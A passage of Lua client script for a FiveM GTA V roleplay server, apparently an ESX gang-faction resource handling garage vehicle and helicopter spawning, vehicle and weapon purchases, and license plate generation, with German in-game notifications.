        if canparkout then
            local foundSpawn, spawnPoint = GetAvailableVehicleSpawnPoint(LastStation, LastPart, LastPartNum)
         
            if foundSpawn then
                isInShopMenu = false
                local vehicleProps = json.decode(info.vehicle)
                ESX.Game.SpawnVehicle(tonumber(data.hash), spawnPoint.coords, spawnPoint.heading, function(vehicle)
                
                    ESX.Game.SetVehicleProperties(vehicle, vehicleProps)
                    exports['awanta_tankstelle']:SetFuel(callback_vehicle, vehicleProps.fuelLevel)
                    SetVehicleNumberPlateText(vehicle, info.plate)
                    
                    local VehicleShopType = Config.Gangs[LastStation].VehicleType
                    if VehicleShopType == "mafia" or VehicleShopType == "gang" or VehicleType == "biker" then
                        TriggerServerEvent('awanta_autoladen:setJobVehicleStateGang', info.plate, 2)
                    else
                        TriggerServerEvent('awanta_autoladen:setJobVehicleState', info.plate, 0)
                    end
                    TaskWarpPedIntoVehicle(PlayerPedId(), vehicle, -1)
                    TriggerEvent("furkan_notify", "#7e0000", "INFORMATION", "Fahrzeug erfolgreich ausgeparkt!", 5000, "frak", PlayerData.job.name)
                    ToggleVehicleMod(vehicle, 22, true) -- toggle xenon
                    SetVehicleXenonLightsColor(vehicle, info.headlights)
                    SetNuiFocus(false, false)
                    SendNUIMessage({
                        action = "showGarage",
                        isBoss = false,
                        state = false
                    })
                end)
            end
        else
            SetNuiFocus(false, false)
            SendNUIMessage({
                action = "showGarage",
                isBoss = false,
                state = false
            })
            TriggerEvent("furkan_notify", "#7e0000", "INFORMATION", "Dein Rang ist zu niedrig um dieses Fahrzeug auszuparken!", 5000, "frak", PlayerData.job.name)
        end
    end, data.plate)
end)

RegisterNUICallback('parkOutHeli', function(data, cb)
    ESX.TriggerServerCallback('awanta_gangscriptweilwireskönnendupic:getVehicleGarageInfos', function(info, canparkout)
    
        if canparkout then
            local foundSpawn, spawnPoint = GetAvailableVehicleSpawnPointHeli(LastStation, LastPart, LastPartNum)
         
            if foundSpawn then
                isInShopMenu = false
                local vehicleProps = json.decode(info.vehicle)
                ESX.Game.SpawnVehicle(tonumber(data.model), spawnPoint.coords, spawnPoint.heading, function(vehicle)
                
                    ESX.Game.SetVehicleProperties(vehicle, vehicleProps)
                    exports['awanta_tankstelle']:SetFuel(callback_vehicle, vehicleProps.fuelLevel)
                    SetVehicleNumberPlateText(vehicle, info.plate)
                    
                    local VehicleShopType = Config.Gangs[LastStation].VehicleType

                    TriggerServerEvent('awanta_autoladen:setJobVehicleState', info.plate, 0)
              
                    TaskWarpPedIntoVehicle(PlayerPedId(), vehicle, -1)
                    TriggerEvent("furkan_notify", "#7e0000", "INFORMATION", "Fahrzeug erfolgreich ausgeparkt!", 5000, "frak", PlayerData.job.name)
                    ToggleVehicleMod(vehicle, 22, true) -- toggle xenon
                    SetVehicleXenonLightsColor(vehicle, info.headlights)
                    SetNuiFocus(false, false)
                    SendNUIMessage({
                        action = "showGarage",
                        isBoss = false,
                        state = false
                    })
                end)
            end
        else
            SetNuiFocus(false, false)
            SendNUIMessage({
                action = "showGarage",
                isBoss = false,
                state = false
            })
            TriggerEvent("furkan_notify", "#7e0000", "INFORMATION", "Dein Rang ist zu niedrig um dieses Fahrzeug auszuparken!", 5000, "frak", PlayerData.job.name)
        end
    end, data.plate)
end)


RegisterNUICallback('buyVehicle', function(data, cb)
    local newPlate = string.sub(PlayerData.job.name, 0, 4) .. ' ' .. GenerateJobPlate()
    local props    = json.decode('{"windowTint":-1,"pearlescentColor":3,"extras":{"12":true},"neonColor":[255,0,255],"fuelLevel":65.0,"plateIndex":4,"modSmokeEnabled":false,"modArmor":-1,"modShifterLeavers":-1,"modAPlate":-1,"neonEnabled":[false,false,false,false],"modEngineBlock":-1,"modDoorSpeaker":-1,"modDashboard":-1,"modFender":-1,"modHorns":-1,"modSteeringWheel":-1,"modGrille":-1,"modAerials":-1,"modTrimA":-1,"modDial":-1,"wheels":0,"wheelColor":156,"modTurbo":false,"modXenon":false,"modTrimB":-1,"modFrontBumper":-1,"modRearBumper":-1,"modHydrolic":-1,"modAirFilter":-1,"modStruts":-1,"modPlateHolder":-1,"modEngine":-1,"tyreSmokeColor":[255,255,255],"dirtLevel":6.0,"modWindows":-1,"modSeats":-1,"modExhaust":-1,"modFrame":-1,"modArchCover":-1,"bodyHealth":1000.0,"modTransmission":-1,"modVanityPlate":-1,"modRoof":-1,"modTrunk":-1,"modSpoilers":-1,"modSuspension":-1,"modSpeakers":-1,"modTank":-1,"modLivery":-1,"modBackWheels":-1,"color2":1,"engineHealth":1000.0,"modRightFender":-1,"modSideSkirt":-1,"modOrnaments":-1,"color1":1,"modHood":-1,"modBrakes":-1,"modFrontWheels":-1}')
    props.plate = newPlate
    props.model = GetHashKey(data.car)
    ESX.TriggerServerCallback('awanta_gangscriptweilwireskönnendupic:buyJobVehicleBad', function (bought)
        if bought then
            ESX.ShowNotification(_U('vehicleshop_bought', data.name, ESX.Math.GroupDigits(data.price)))

            isInShopMenu = false

            ESX.UI.Menu.CloseAll()
    
            DeleteSpawnedVehicles()
            FreezeEntityPosition(playerPed, false)
            SetEntityVisible(playerPed, true)
           
        else
            ESX.ShowNotification(_U('vehicleshop_money'))
            ESX.UI.Menu.CloseAll()
    
            DeleteSpawnedVehicles()
            FreezeEntityPosition(playerPed, false)
            SetEntityVisible(playerPed, true)
        
            ESX.Game.Teleport(playerPed, savedCoords)
                
        end
    end, props, "car", Config.Gangs[LastStation].VehicleType)
end)

RegisterNUICallback('buyWeapon', function(data, cb)
    ESX.TriggerServerCallback('awantavgangscript:getJobWeapon',function(weapon)
        if weapon then
            TriggerServerEvent('awantavgangscript:buyJobWeapon', data.weapon)
        else
            
            TriggerServerEvent('awantavgangscript:selectJobWeapon', data.weapon)
        end
    end, data.weapon)
end)
Citizen.CreateThread(function()
    while true do
        Wait(0)
        if isInShopMenu then
            ESX.ShowHelpNotification('Drücke ~INPUT_CELLPHONE_CANCEL~ um den Shop zu verlassen')
            local playerPed = GetPlayerPed(-1)
            if IsControlJustPressed(0, 177) then
                ESX.UI.Menu.CloseAll()
    
                DeleteSpawnedVehicles()
                FreezeEntityPosition(playerPed, false)
                SetEntityVisible(playerPed, true)
        
                isInShopMenu = false
                ESX.Game.Teleport(playerPed, savedCoords)
            
            end
        end
    end
end)



RegisterNetEvent('awanta_gangscript:loadProps')
AddEventHandler('awanta_gangscript:loadProps', function(netId, plate, props)

    while (not NetworkDoesEntityExistWithNetworkId(netId)) do
        Citizen.Wait(0)
    end

    local vehicle = NetworkGetEntityFromNetworkId(netId)

    if (DoesEntityExist(vehicle)) then
        ESX.Game.SetVehicleProperties(vehicle, props)
    end
end)
local NumberCharset = {}
local Charset = {}

for i = 48,  57 do table.insert(NumberCharset, string.char(i)) end

for i = 65,  90 do table.insert(Charset, string.char(i)) end
for i = 97, 122 do table.insert(Charset, string.char(i)) end

function GenerateJobPlate()
    local generatedPlate
    local doBreak = false

    while true do
        Citizen.Wait(2)
        math.randomseed(GetGameTimer())

        generatedPlate = string.upper(GetRandomNumber(3))
    

        ESX.TriggerServerCallback('awanta_vehicleshop:isPlateTaken', function(isPlateTaken)
            if not isPlateTaken then
                doBreak = true
            end
        end, generatedPlate)

        if doBreak then
            break
        end
    end
    return generatedPlate
end


-- mixing async with sync tasks
function IsPlateTaken(plate)
    local callback = 'waiting'

    ESX.TriggerServerCallback('awanta_vehicleshop:isPlateTaken', function(isPlateTaken)
        callback = isPlateTaken
    end, plate)

    while type(callback) == 'string' do
        Citizen.Wait(0)
    end

    return callback
end

function GetRandomNumber(length)
    Citizen.Wait(0)
    math.randomseed(GetGameTimer())
    if length > 0 then
        return GetRandomNumber(length - 1) .. NumberCharset[math.random(1, #NumberCharset)]
    else
        return ''
    end
end

function GetRandomLetter(length)
    Citizen.Wait(0)
    math.randomseed(GetGameTimer())
    if length > 0 then
        return GetRandomLetter(length - 1) .. Charset[math.random(1, #Charset)]
    else
        return ''
    end
end